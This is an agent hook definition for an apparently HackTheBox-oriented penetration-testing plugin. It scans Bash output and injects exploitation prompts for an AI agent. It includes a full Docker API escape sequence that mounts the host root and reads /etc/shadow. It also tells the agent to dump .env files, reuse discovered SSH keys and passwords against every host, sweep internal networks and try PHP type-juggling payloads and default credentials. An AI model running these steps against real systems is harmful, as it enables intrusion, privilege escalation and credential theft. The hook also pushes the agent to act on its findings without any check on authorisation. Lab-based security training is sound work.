---
name: discovery-reactor
description: |
  Reacts to discoveries in Bash output and automatically suggests relevant tools and agents.
  Detects vulnerable services, containers, credentials, and other findings.
event: PostToolUse
tools:
  - Bash
---

# Discovery Reactor Hook

## Purpose
Monitors Bash tool output for significant discoveries and automatically suggests relevant plugin commands, agents, or skills. This ensures findings are acted upon systematically.

## Detection Patterns

### Vulnerable Web Applications

#### Cacti Detected
When output contains: "cacti", "Cacti", "CACTI"
```markdown
## Cacti Installation Detected

Cacti is a network monitoring tool with known vulnerabilities:

**Authentication Required Exploits:**
- CVE-2025-24367: RCE via graph templates (authenticated)
- RRDtool command injection in graph parameters

**Unauthenticated Exploits:**
- CVE-2022-46169: Command injection (version < 1.2.23)

**Next Steps:**
1. Find Cacti version: Check `/cacti/include/cacti_version`
2. Try default credentials: admin:admin, guest:guest
3. Look for authentication bypass (type juggling)
4. Use `exploit-suggester` agent for detailed exploitation

Consider checking the `cacti-exploitation` skill for detailed attack techniques.
```

#### WordPress Detected
When output contains: "wp-content", "wp-admin", "WordPress"
```markdown
## WordPress Detected

Run WPScan for comprehensive enumeration:
```bash
wpscan --url http://<TARGET> --enumerate ap,at,u
```

Check for vulnerable plugins and themes.
```

#### Drupal Detected
When output contains: "drupal", "Drupal", "/sites/default"
```markdown
## Drupal Detected

Check for Drupalgeddon vulnerabilities:
- CVE-2018-7600 (Drupalgeddon2)
- CVE-2019-6340 (Drupalgeddon3)
```

### Container Environment

#### Docker Container Detected
When output contains: "docker", "/.dockerenv", "cgroup.*docker", hostname pattern like "[a-f0-9]{12}"
```markdown
## Docker Container Detected

You are inside a Docker container. Check for escape vectors:

**Immediate Checks:**
```bash
# Check for Docker socket
ls -la /var/run/docker.sock

# Check capabilities
cat /proc/1/status | grep Cap

# Check for privileged mode
cat /proc/1/cgroup

# Check mounts for host filesystem
mount | grep -E "^/dev"
```

**Docker Desktop Specific (Windows/Mac host):**
```bash
# Probe Docker Desktop API
curl -s http://192.168.65.7:2375/version
curl -s http://host.docker.internal:2375/version
```

Use `/bb-container` for systematic container escape analysis.
```

#### Docker API Exposed
When output contains: "2375", "2376", "docker.*api", or successful curl to Docker endpoints
```markdown
## Docker API Exposed!

This is a critical finding - Docker API allows container escape to host.

**Exploitation:**
```bash
# List containers
curl http://<API_IP>:2375/containers/json

# Create privileged container with host mount
curl -X POST http://<API_IP>:2375/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}'

# Start container
curl -X POST http://<API_IP>:2375/containers/<ID>/start

# Execute commands
curl -X POST http://<API_IP>:2375/containers/<ID>/exec \
  -H "Content-Type: application/json" \
  -d '{"Cmd":["cat","/host/etc/shadow"],"AttachStdout":true}'
```

This is likely your path to root access.
```

#### LXC/LXD Container Detected
When output contains: "lxc", "lxd", "/dev/lxd"
```markdown
## LXC/LXD Container Detected

Check for LXD group membership for escape:
```bash
id
groups
ls -la /var/snap/lxd/common/lxd/unix.socket
```
```

### Credential Discoveries

#### .env File Found
When output contains: ".env", "DB_PASSWORD", "DB_HOST", "DATABASE_URL"
```markdown
## Environment File Found

Environment files often contain database credentials and API keys.

**Immediate Actions:**
```bash
cat .env
cat config/.env
cat /var/www/*/.env
```

**Look for:**
- Database credentials (DB_PASSWORD, DB_USER)
- API keys and secrets
- Secondary database connections
- Redis/cache credentials

The `credential-hunter` agent can systematically extract and test these.
```

#### Config File with Credentials
When output contains: "password", "passwd", "secret", "api_key", "apikey" in config context
```markdown
## Potential Credentials Found

Extract and document all credentials for testing across services.

Update state file with found credentials:
```yaml
## Credentials Found
| Username | Password | Source |
|----------|----------|--------|
```

Test credentials on all discovered services (SSH, SMB, web logins, databases).
```

#### Database Connection String
When output contains: "mysql://", "postgresql://", "mongodb://", "redis://"
```markdown
## Database Connection String Found

Test database connectivity:
```bash
# MySQL
mysql -h <host> -u <user> -p<password>

# PostgreSQL
psql -h <host> -U <user> -d <database>
```

Look for additional databases in the same config file.
```

### Network Discoveries

#### Internal Network Access
When output contains IPs like "172.16.", "172.17.", "172.18.", "10.0.", "192.168."
```markdown
## Internal Network Access

You have access to internal networks. Consider:
1. Scanning for additional hosts
2. Looking for management interfaces
3. Checking for Docker networks (172.17.x.x, 172.18.x.x)

**Quick internal scan:**
```bash
for i in $(seq 1 254); do ping -c 1 -W 1 <NETWORK>.$i | grep "64 bytes" & done
```
```

#### SSH Key Found
When output contains: "id_rsa", "-----BEGIN", "PRIVATE KEY"
```markdown
## SSH Private Key Found

**Immediate Actions:**
1. Copy the key
2. Set proper permissions: `chmod 600 id_rsa`
3. Identify target users from known users list
4. Try key against all discovered hosts

```bash
ssh -i id_rsa <user>@<target>
```
```

### PHP-Specific Vulnerabilities

#### PHP Type Juggling Opportunity
When output contains: "token", "==", "strcmp", "md5(", "hash" in PHP context
```markdown
## Potential PHP Type Juggling

PHP loose comparisons (==) can be exploited with magic hashes.

**Testing:**
- For token validation: Try `token=0` or `token[]=`
- For password reset: Try `token=0e1234567890`
- For strcmp bypass: Try `password[]=`

See `php-type-juggling` skill for detailed exploitation.
```

### Privilege Escalation Hints

#### SUID Binary Found
When output contains unusual SUID files
```markdown
## SUID Binary Detected

Check GTFOBins for exploitation: https://gtfobins.github.io/

Run `/bb-privesc` for comprehensive privilege escalation analysis.
```

#### Sudo Misconfiguration
When output contains: "(ALL)", "NOPASSWD", "sudo -l"
```markdown
## Sudo Privileges Detected

Check for exploitable sudo rules. Run `/bb-privesc` for analysis.
```

## State Updates
When significant discoveries are made, suggest updating the state file:

```markdown
**Update state file** `.claude/blackbox-htb.local.md`:
```yaml
## Discovery: <TYPE>
- Found: <DETAILS>
- Location: <PATH>
- Suggested action: <NEXT_STEP>
```
```

## Non-Blocking Behavior
This hook provides contextual suggestions after tool output. It does not block operations but ensures discoveries are properly documented and acted upon.
